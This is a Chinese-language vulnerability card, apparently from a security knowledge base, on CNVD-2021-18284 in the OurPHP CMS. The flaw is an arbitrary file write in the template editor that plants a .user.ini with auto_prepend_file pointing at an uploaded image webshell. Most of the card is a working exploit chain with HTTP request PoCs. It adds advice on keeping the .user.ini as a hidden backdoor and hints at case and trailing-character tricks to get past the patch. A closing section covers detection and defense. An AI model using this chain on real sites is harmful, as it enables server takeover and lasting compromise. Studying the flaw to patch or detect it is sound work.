---
id: web-generic-file-upload-ourphp-user-ini-blacklist-cnvd-2021-18284
title: OurPHP V3.0.0 ourphp_filebox.php 任意文件写入：后缀黑名单漏 .user.ini，auto_prepend_file 包含图片马 getshell（CNVD-2021-18284）
type: scenario
domain: web
path: web/generic/file-upload
technique: ourphp-filebox-user-ini-upload-blacklist-bypass
aliases:
- CNVD-2021-18284
- OurPHP 任意文件上传
- ourphp_filebox.php
- .user.ini 黑名单绕过
- auto_prepend_file 图片马
- 在线模板编辑写 .user.ini
tags:
- php
- cms
- ourphp
- file-upload
- user-ini
- blacklist-bypass
- auto-prepend-file
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
affected_versions: OurPHP V3.0.0
verification:
  verified_by: verifier-V758
  verified_at: '2026-11-14T14:02:01+08:00'
  notes: 已对照原文与13张截图核对：补丁 diff（img02 第226行补丁后追加 .ini/.user.ini）、后台在线模板编辑（v2.1.0）、POST ourphp_filebox.php?path=edit&ok 的 code/md 参数、源码 209/213/226/231 行（md explode+MD5($md[0].$ourphp[safecode])、内容过滤 <?php/<%/language="php"、后缀黑名单 asp/.aspx/.jsp/.htaccess、fopen/fwrite 写入）、缩略图上传回显 /function/uploadfile/20220902/20220902151415_20857.jpg、写 ../../.user.ini 返回编辑成功、根目录 .user.ini 内容、刷新页面 phpinfo(PHP 5.6.9) 被包含，均与卡一致。修正：md 校验公式由 md5(path+ourphp+safecode) 改为原文实际的 MD5($md[0].$ourphp[safecode])；safecode 为配置安全码值而非字面量。affected_versions 按原文显式 OurPHP V3.0.0 设置；实验环境 v2.1.0 已在正文区分。dedup 为 new（同 CMS 模板 {system} 标签渲染 RCE 与通用 .user.ini 卡均为 related，不同链）。未验证点：未复现；补丁后黑名单仅挡字面 .ini/.user.ini，大小写/尾随字符变体为通用推断未实测。
---

## 一句话结论

OurPHP V3.0.0 的 `ourphp_filebox.php` 在线模板编辑用 `code`/`md` 两个参数把任意内容写入任意路径，写入前只检查内容是否含 `<?php`、`<%`、`language="php"`，后缀黑名单只拦 `asp/aspx/jsp/.htaccess` 等脚本后缀，漏掉 `.user.ini`；攻击者可在 Web 根目录写入 `auto_prepend_file=<图片马路径>`，再经图片上传落一张图片马，目录下任意 PHP 页面执行前都会自动包含图片马（含 300 秒 `user_ini.cache_ttl` 缓存），从而 getshell 并可留存后门。

## 原理

- **任意文件写入点**：模板编辑器 `ourphp_filebox.php?path=edit&ok` 接收 POST `code`（编辑器内容）与 `md`（目标文件路径，格式为 `<path>|<md5(path . $ourphp['safecode'])>`），校验通过后 `fopen($md[0],'w')` + `fwrite($filego,$code)` 把 `code` 原样写入 `md[0]`。`md` 可控即等价于任意路径写文件。
- **内容过滤可绕过**：代码只做 `strstr($code,"<?php")`、`strstr($code,"<%")`、`strstr($code,'language="php"')` 等字符串检查；`.user.ini` 的内容 `auto_prepend_file=/path/horse.jpg` 不含这些片段，顺利通过。
- **后缀黑名单缺口**：原版 `strstr($md[0],"asp") || strstr($md[0],".aspx") || strstr($md[0],".jsp") || strstr($md[0],".htaccess")`（补丁版才追加 `.ini`、`.user.ini`）。`.user.ini` 不在名单里，可写入 Web 根目录。
- **.user.ini 生效机制**：PHP 在 CGI/FastCGI（PHP-FPM）下会从脚本所在目录向上逐级查找 `.user.ini`，按其中 `PHP_INI_PERDIR`/`PHP_INI_ALL` 项覆盖配置；`auto_prepend_file` 属 `PHP_INI_PERDIR`，含义是“每个脚本执行前先包含该文件”，被包含文件不看扩展名、只按 PHP 代码解析。因此把 `.user.ini` 放到 Web 根，站点下所有 PHP 页面执行前都会加载图片马。
- **为什么先传图片马**：图片上传点（如缩略图）通过图片类型/后缀检查，返回落盘路径；图片马内容是 `<?php ...?>` 但扩展名是 `.jpg`，不含危险后缀即可落地。`.user.ini` 只负责“指向它”，真正执行的是被包含的图片马。
- **缓存**：`.user.ini` 默认 `user_ini.cache_ttl=300` 秒，上传后最长约 5 分钟生效（或等 PHP-FPM 重启/重载），期间刷新页面无反应属正常现象。

## 触发条件

- 目标为 OurPHP V3.0.0（原文标注的影响版本；实验环境后台显示 v2.1.0，补丁 diff 为 `.user.ini` 加入黑名单）。
- 已有后台管理员会话，可访问「全局 → 在线模板编辑」/`ourphp_filebox.php?path=edit&ok`。
- 运行环境为 PHP CGI/FastCGI，`.user.ini` 机制未被禁用（`user_ini.filename` 未置空），且 Web 根/上传目录可写、可被 Web 访问。
- 存在可上传图片且回显上传路径的功能点（原文为缩略图上传 `/function/editor/php/upload_json.php?dir=image`）。

## 利用步骤

1. 登录后台，打开在线模板编辑，抓包确认路由与参数：`POST /client/manage/ourphp_filebox.php?path=edit&ok`，参数 `code`、`md`。
2. 在内容编辑/缩略图处上传图片马（如 phpinfo 或一句话），记录返回的上传路径：

```text
POST /function/editor/php/upload_json.php?dir=image
→ {"error":0,"url":"/function/uploadfile/20220902/20220902151415_20857.jpg"}
```

3. 计算 `md` 的校验值：`md5(path . $ourphp['safecode'])`（原文 213 行 `$md2 = MD5($md[0].$ourphp['safecode'])`，safecode 为程序配置里的安全码值，可从源码/配置获取），拼成 `<path>|<md5>`。
4. 通过模板编辑把 `.user.ini` 写到 Web 根：

```text
POST /client/manage/ourphp_filebox.php?path=edit&ok
code=auto_prepend_file=/function/uploadfile/20220902/20220902151415_20857.jpg
md=../../.user.ini|<md5(../../.user.ini . $ourphp['safecode'])>（原文截图中为一段 32 位 md5 校验值）
→ 编辑成功!
```

5. 等待 `user_ini.cache_ttl`（约 5 分钟）后访问任意 PHP 页面，图片马被自动包含；原文用 phpinfo 图片马验证，页面直接输出 PHP Version 5.6.9。
6. 将图片马换成一句话/内存马等内容即可长期控制；`.user.ini` 本身可作为隐蔽后门保留。

## PoC

```text
# 1) 上传图片马（后台内容编辑-缩略图上传），记录回显路径
POST /function/editor/php/upload_json.php?dir=image HTTP/1.1
Content-Type: multipart/form-data; boundary=...
→ {"error":0,"url":"/function/uploadfile/20220902/20220902151415_20857.jpg"}

# 2) 写 .user.ini 到 Web 根（code 内容不含 <?php/<%/language="php"）
POST /client/manage/ourphp_filebox.php?path=edit&ok HTTP/1.1
Content-Type: application/x-www-form-urlencoded

code=auto_prepend_file=/function/uploadfile/20220902/20220902151415_20857.jpg&md=../../.user.ini|8d9a...（md5 校验值）

# 3) 等待 user_ini.cache_ttl（默认 300s）后访问任意 PHP 页面，图片马被包含
GET /admin.php?ourphp=admin HTTP/1.1
→ 输出 PHP Version 5.6.9（phpinfo 图片马执行）
```

原文环境：Apache 2.4.39 (Win64) + PHP 5.6.9，OurPHP 后台（系统版本 v2.1.0），`code` 写入 `/function/uploadfile/...jpg`、`md` 写入根目录 `.user.ini`。

## 变体与关联

- **通用 .user.ini auto_prepend_file**：不依赖本 CMS 的包含原理与缓存细节见 [[web-php-file-inclusion-user-ini-auto-prepend-rce]]。
- **同 CMS 的模板编辑器代码执行**：`ourphp_filebox.php` 直接编辑模板插入 `{system(...)}` 标签，见 [[web-php-rce-ourphpcms-template-editor-system-tag]]（同文件、不同 sink）。
- **.htaccess 同类配置上传**：Apache 环境下上传 `.htaccess` 改写解析器，见 [[web-generic-file-upload-htaccess-handler-override]]、[[web-generic-file-upload-htaccess-auto-append-php-filter-base64]]。
- **补丁绕过**：官方补丁把 `.ini`、`.user.ini` 加入后缀黑名单；若只拦 `.ini`，可尝试大小写/尾随点/空格等 Windows 文件名变体（本卡不展开，需结合目标文件系统验证）。

## 检测与防御

- 上传/写入函数按扩展名白名单（仅允许图片后缀）并统一重命名，禁止点文件（`.user.ini`、`.htaccess`）与 `.ini` 落地。
- 在 PHP 配置中设 `user_ini.filename=` 为空，禁用 `.user.ini` 机制；Web 根目录设为不可写。
- 模板编辑器的 `md` 路径限制在模板目录内（`realpath` 校验前缀），禁止 `../`；后台操作强制二次认证与审计。
- 监控 Web 目录新增/修改的 `.user.ini`、`.htaccess` 文件与 `fopen(...,'w')` 写入行为；WAF 拦截 `auto_prepend_file`、`auto_append_file` 等关键字。
- 及时升级 OurPHP 至修复版本，核对官方补丁 diff（`strstr($md[0],".ini") || strstr($md[0],".user.ini")`）。
